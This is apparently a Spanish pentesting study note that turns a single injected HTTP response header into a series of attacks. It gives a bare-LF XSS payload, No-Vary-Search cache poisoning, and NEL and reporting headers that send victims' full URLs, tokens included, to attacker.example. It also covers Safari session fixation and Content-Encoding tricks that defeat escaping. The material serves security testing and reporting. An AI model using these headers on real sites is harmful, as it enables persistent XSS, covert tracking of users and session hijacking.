---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - HTTP/CRLF
Descripción: "Una sola cabecera controlada da XSS, envenenamiento de caché persistente, fijación de sesión y un logger de URLs que sobrevive al reinicio del navegador"
Fecha de actualización: 2026-12-29
Nota previa: "[[23 - Evasión de WAF y filtros en ataques HTTP]]"
Nota siguiente: "[[25 - De la cabecera al middleware - cache compartida y bypass de service mesh]]"
Area: "[[HTTP Attacks.base|HTTP Attacks]]"
---

La *response header injection* se triaja mal. Cuando no se llega a [[03 - HTTP Response Splitting|response splitting]] completo ni a [[20 - CRLF-Powered Desync - de header injection a desync|desync]], el reporte acaba en "informativo: se puede inyectar una cabecera, sin impacto demostrado". <mark style="background: #FF5582A6;">Con **una sola cabecera** y sin partir la respuesta se consigue XSS, envenenamiento de caché que sobrevive al reinicio del navegador, fijación de sesión y un registrador permanente de todas las URLs que visita la víctima.</mark>

Todo lo que sigue sale de la investigación de Gareth Heyes de diciembre de 2026, que revisó el código fuente de Chrome, Firefox y Safari para ver qué se puede forzar con una cabecera controlada.

# El salto de línea que no filtras: Firefox y el LF suelto

Antes de nada, el filtro. Casi todo el mundo filtra `\r\n`:

> Firefox parte las cabeceras en un `\n` **suelto**, sin `\r` delante.

Así que un filtro que solo busca CRLF deja pasar esto en Firefox:

```text
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
```

<mark style="background: #FFB8EBA6;">Solo aplica a HTTP/1.1</mark>: la investigación confirma que HTTP/2 y HTTP/3 rechazan saltos de línea en los valores de cabecera, porque van en campos binarios y no delimitados por texto ([[13 - Introducción a HTTP2|HTTP/2]]). Si el objetivo es h2-only, este vector no existe.

# `No-Vary-Search`: convertir un XSS reflejado en uno almacenado

Esta es la de mayor impacto, y está activa por defecto en Chrome.

```http
No-Vary-Search: params
Cache-Control: max-age=31536000
```

`params` a secas es un booleano, y MDN lo define así: el navegador *"should not create separate cache entries for responses that differ only by the presence, order, or value of any parameter"*. <mark style="background: #8000E1A6;">O sea que **toda** la query string deja de formar parte de la clave de caché</mark>. La respuesta —con tu payload reflejado dentro— queda cacheada para cualquier query string de esa ruta.

Las tres directivas, por si el filtro del objetivo bloquea una:

| Directiva | Qué ignora |
| - | - |
| `params` | **Todos** los parámetros: presencia, orden y valor |
| `params=("a" "b")` | Solo los listados; el resto siguen formando parte de la clave |
| `key-order` | Solo el **orden**: *"the browser should not create a separate cache entry … if the order in which parameters appear in the URL is the only difference"* |
| `except=("id")` | Al revés: excluye del ignorado. <mark style="background: #FFB8EBA6;">Requiere un `params` booleano para surtir efecto</mark>, no vale sola |

<mark style="background: #FFB86CA6;">Con `params` a secas tienes el caso fuerte; con `key-order` tienes un caso más débil pero igualmente envenenable</mark> si el payload cabe reordenando parámetros que la app ya acepta.

<mark style="background: #8000E1A6;">Eso convierte un XSS reflejado en uno efectivamente almacenado</mark>, y la caché del navegador persiste **entre reinicios**. La víctima ya no necesita hacer clic en tu enlace: visita la ruta normal y recibe tu payload.

> [!warning]+ La limitación que hay que medir antes de reportar
> La clave de caché incluye la navegación top-level cross-site, así que **solo los accesos cross-site posteriores** aciertan la entrada envenenada: la víctima tiene que llegar desde otro sitio (un enlace), no escribiendo la URL. Es una restricción real que hay que incluir en el reporte, no esconder — pero sigue siendo trivial de cumplir en un escenario de phishing.

Es un primo cercano del [[01 - Introducción a Web Cache Poisoning|envenenamiento de caché]] clásico, pero ocurre **en el navegador de la víctima**, no en un proxy compartido: no hay CDN que purgar.

# `Reporting-Endpoints`: usar los informes del navegador como exfiltración

Las cabeceras de *reporting* están pensadas para que el sitio reciba telemetría de seguridad. Si controlas una cabecera, el destinatario eres tú. Todas necesitan declarar el endpoint:

```http
Reporting-Endpoints: ep="https://attacker.example/collect"
```

| Cabecera inyectada | Navegadores | Qué te llega |
| - | - | - |
| `Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep` | Chrome, Safari, Firefox | <mark style="background: #FFB86CA6;">Los primeros 40 caracteres de **cada script inline y cada manejador de evento**</mark> |
| `Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; report-to ep` | Chrome, Firefox, Safari | Cada cadena que pasa por un sink de inyección del DOM, **con el nombre del sink** (`innerHTML`, `eval`, `setTimeout`) y 40 caracteres |
| `Connection-Allowlist-Report-Only: ();report-to=ep` | Chrome | Cada conexión de la página, **incluida la URL completa del documento con su query string** |

La segunda fila es la joya para el recon: <mark style="background: #ADCCFFA6;">`require-trusted-types-for` en modo report-only convierte el navegador de la víctima en un mapeador de sinks del DOM</mark> y te lo manda a ti. Es exactamente la información que buscarías a mano con DOM Invader, pero sobre la sesión real de un usuario autenticado.

La tercera requiere que tanto la página como el endpoint sean HTTPS, y la subida es una petición cross-origin con preflight CORS.

## El logger permanente: NEL

*Network Error Logging* lleva la idea al extremo, porque su configuración **persiste**:

```http
Report-To: {"group":"ep","max_age":2147483647,"endpoints":[{"url":"https://attacker.example/collect"}]}
NEL: {"report_to":"ep","max_age":2147483647,"success_fraction":1.0}
```

Dos valores lo explican todo:

- **`max_age: 2147483647`** es el máximo que acepta Chrome: ~68 años.
- **`success_fraction: 1.0`** registra también las peticiones **con éxito**. El valor por defecto es `0.0` — solo fallos — y por eso NEL pasa por inofensivo.

<mark style="background: #FF5582A6;">El resultado es que el navegador te reporta todas las peticiones a ese origen, con la URL completa</mark>. La investigación muestra informes conteniendo tokens de reseteo y de acceso en la query string. Johan Carlsson usó esta técnica contra GitLab.

Requisitos: respuesta HTTPS sin errores de certificado y sin proxy, y un colector HTTPS que conteste el preflight CORS. Se limpia con el propio `NEL` del sitio o `max_age=0`, con `Clear-Site-Data`, o borrando datos de navegación — <mark style="background: #FFB8EBA6;">o sea que la víctima no lo nota ni lo quita sola</mark>.

# `Clear-Site-Data`: fijación de sesión en Safari

```http
Clear-Site-Data: "cookies", "storage"
Set-Cookie: session=<la del atacante>
```

Solo Safari, solo HTTPS, y **los valores tienen que ir entre comillas**. El efecto es que la víctima queda deslogueada y con tu cookie puesta:

- Si la aplicación **conserva el identificador de sesión al hacer login**, tu sesión pre-login queda autenticada con la cuenta de la víctima → [[18 - Gestión de sesión y cookies modernas|fijación de sesión]] completa.
- Si lo regenera, te queda un login CSRF: la víctima acaba dentro de **tu** cuenta, y todo lo que haga a partir de ahí lo ves tú.

La variante fiable usa **dos respuestas** (una limpia, otra pone la cookie) porque el orden de aplicación de Safari no se pudo confirmar leyendo el código.

# `Content-Encoding`: XSS a través de un JSON escapado

La más retorcida, y la que rompe una suposición muy extendida. Si el servidor escapa correctamente la salida (`htmlspecialchars`, `JSON.stringify`) parece que no hay XSS. Pero:

> Inyectar `Content-Encoding: gzip`, `br` o `deflate` hace que el navegador **descomprima el cuerpo**. El escapado se aplicó a los bytes comprimidos, que no contienen ningún `<` literal.

O sea que <mark style="background: #8000E1A6;">el escapado se vuelve irrelevante porque opera sobre un contenido que todavía no es HTML</mark>. Dos variantes documentadas:

- **Brotli**: la investigación encontró un flujo de 43 bytes que descomprime a `<script>alert(1)</script>`. Requiere que el flujo empiece el cuerpo, y `htmlspecialchars` con `ENT_SUBSTITUTE` (PHP 8.1+) rompe los bytes altos.
- **Deflate con prefijo fijo**: el prefijo del servidor (`{"data":"`) pasa a formar parte del flujo deflate y la entrada del atacante lo continúa. Se encontró un valor de 90 bytes que sobrevive a `htmlspecialchars` y descomprime a un `<img src onerror=…>`. <mark style="background: #FFB8EBA6;">Es sensible al formato exacto</mark>: funcionan `{"data":"`, `{"q":"?`, `["` y `callback({"q":"`, pero **no** un JSON con sangría donde el `{` va seguido de salto de línea.

Y un detalle de Chrome que ayuda a colocar el `Content-Type`: Chrome **une múltiples cabeceras `Content-Type` y usa la última parseable**, así que basta inyectar `Content-Type: text/html` después de la del servidor, o `Content-Type: text/html;x="` antes. Un charset como `ISO-2022-JP` también puede romper el escapado.

# Inyección de CSS vía `Link`

Menor, pero útil para *content spoofing* y para [[11 - HTML Injection, Content Spoofing y Dangling Markup|exfiltración por CSS]]. Firefox honra hojas de estilo declaradas en una cabecera `Link` con URL `data:`:

```http
Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"
```

# Cómo probarlo, en orden

```mermaid
flowchart TD
    A["Cabecera controlada confirmada"] --> B{"¿Pasa \n suelto?"}
    B -->|Sí, Firefox| C["Content-Type: text/html → XSS directo"]
    B -->|No| D{"¿Chrome?"}
    D -->|Sí| E["No-Vary-Search + max-age<br/>XSS reflejado → persistente"]
    D -->|Sí| F["NEL + success_fraction 1.0<br/>logger de URLs permanente"]
    D -->|Sí| G["CSP-Report-Only + require-trusted-types-for<br/>mapa de sinks del DOM"]
    D -->|No, Safari| H["Clear-Site-Data + Set-Cookie<br/>fijación de sesión"]
    E --> I["¿La salida va escapada?"]
    I -->|Sí| J["Content-Encoding: br/deflate<br/>el escapado deja de aplicar"]
```

> [!important]+ Lo que cambia en el reporte
> El error de triaje es describir el hallazgo como "inyección de cabecera" y dejar que el programa decida el impacto. <mark style="background: #FF5582A6;">Hay que elegir **una** de estas cadenas, ejecutarla y reportar el impacto final</mark>: "XSS persistente en el navegador de la víctima" o "exfiltración continua de URLs con tokens" se triajan de forma radicalmente distinta a "se puede inyectar `\n`". El navegador del objetivo decide cuál de las cadenas aplica, así que indícalo.

> [!danger]+ `No-Vary-Search` y NEL son persistentes
> Las dos sobreviven al cierre del navegador. En un engagement con alcance limitado, envenenar la caché o instalar un colector NEL en el navegador de un usuario real **no se deshace solo**. Pruébalas contra tu propio navegador y documenta la limpieza (`max_age=0`, `Clear-Site-Data`), igual que con [[15 - Persistencia post-XSS con Service Workers|los Service Workers]].

Todo lo anterior ocurre en el **navegador** de la víctima. La misma cabecera inyectada tiene una segunda familia de impactos sobre la **infraestructura** —forzar la caché compartida de un proxy inverso y tunelizar peticiones a través de la autorización de un *service mesh*—, que no depende del navegador del objetivo y suele triajarse más alto: [[25 - De la cabecera al middleware - cache compartida y bypass de service mesh]].

## Fuentes

- [PortSwigger Research — What damage can you do with response header injection?](https://portswigger.net/research/response-header-injection) (Gareth Heyes, 17-dic-2026) — **la fuente de todo el contenido de esta nota**: el LF suelto de Firefox y su restricción a HTTP/1.1, `No-Vary-Search` con su caveat de clave de caché, las tres cabeceras de reporting con sus navegadores, los valores de NEL (`2147483647` como máximo de Chrome y `success_fraction` por defecto `0.0`), la fijación de sesión en Safari con comillas obligatorias, los flujos de Brotli y deflate con sus tamaños y prefijos, el comportamiento de Chrome al unir `Content-Type`, y la cabecera `Link` con CSS
- Herramientas publicadas con la investigación: [hackvertor/response-header-injection](https://github.com/hackvertor/response-header-injection) y [hackvertor/frag](https://github.com/hackvertor/frag) (inyección de CSS)
- El uso de NEL contra GitLab se atribuye en el artículo a Johan Carlsson
- [MDN — `No-Vary-Search`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/No-Vary-Search) — las tres directivas con sus definiciones verbatim y la dependencia de `except` respecto a `params`. La spec se movió de WICG a un draft del IETF
- Consultado el 2026-12-21; `No-Vary-Search` verificado contra MDN el 2026-12-22
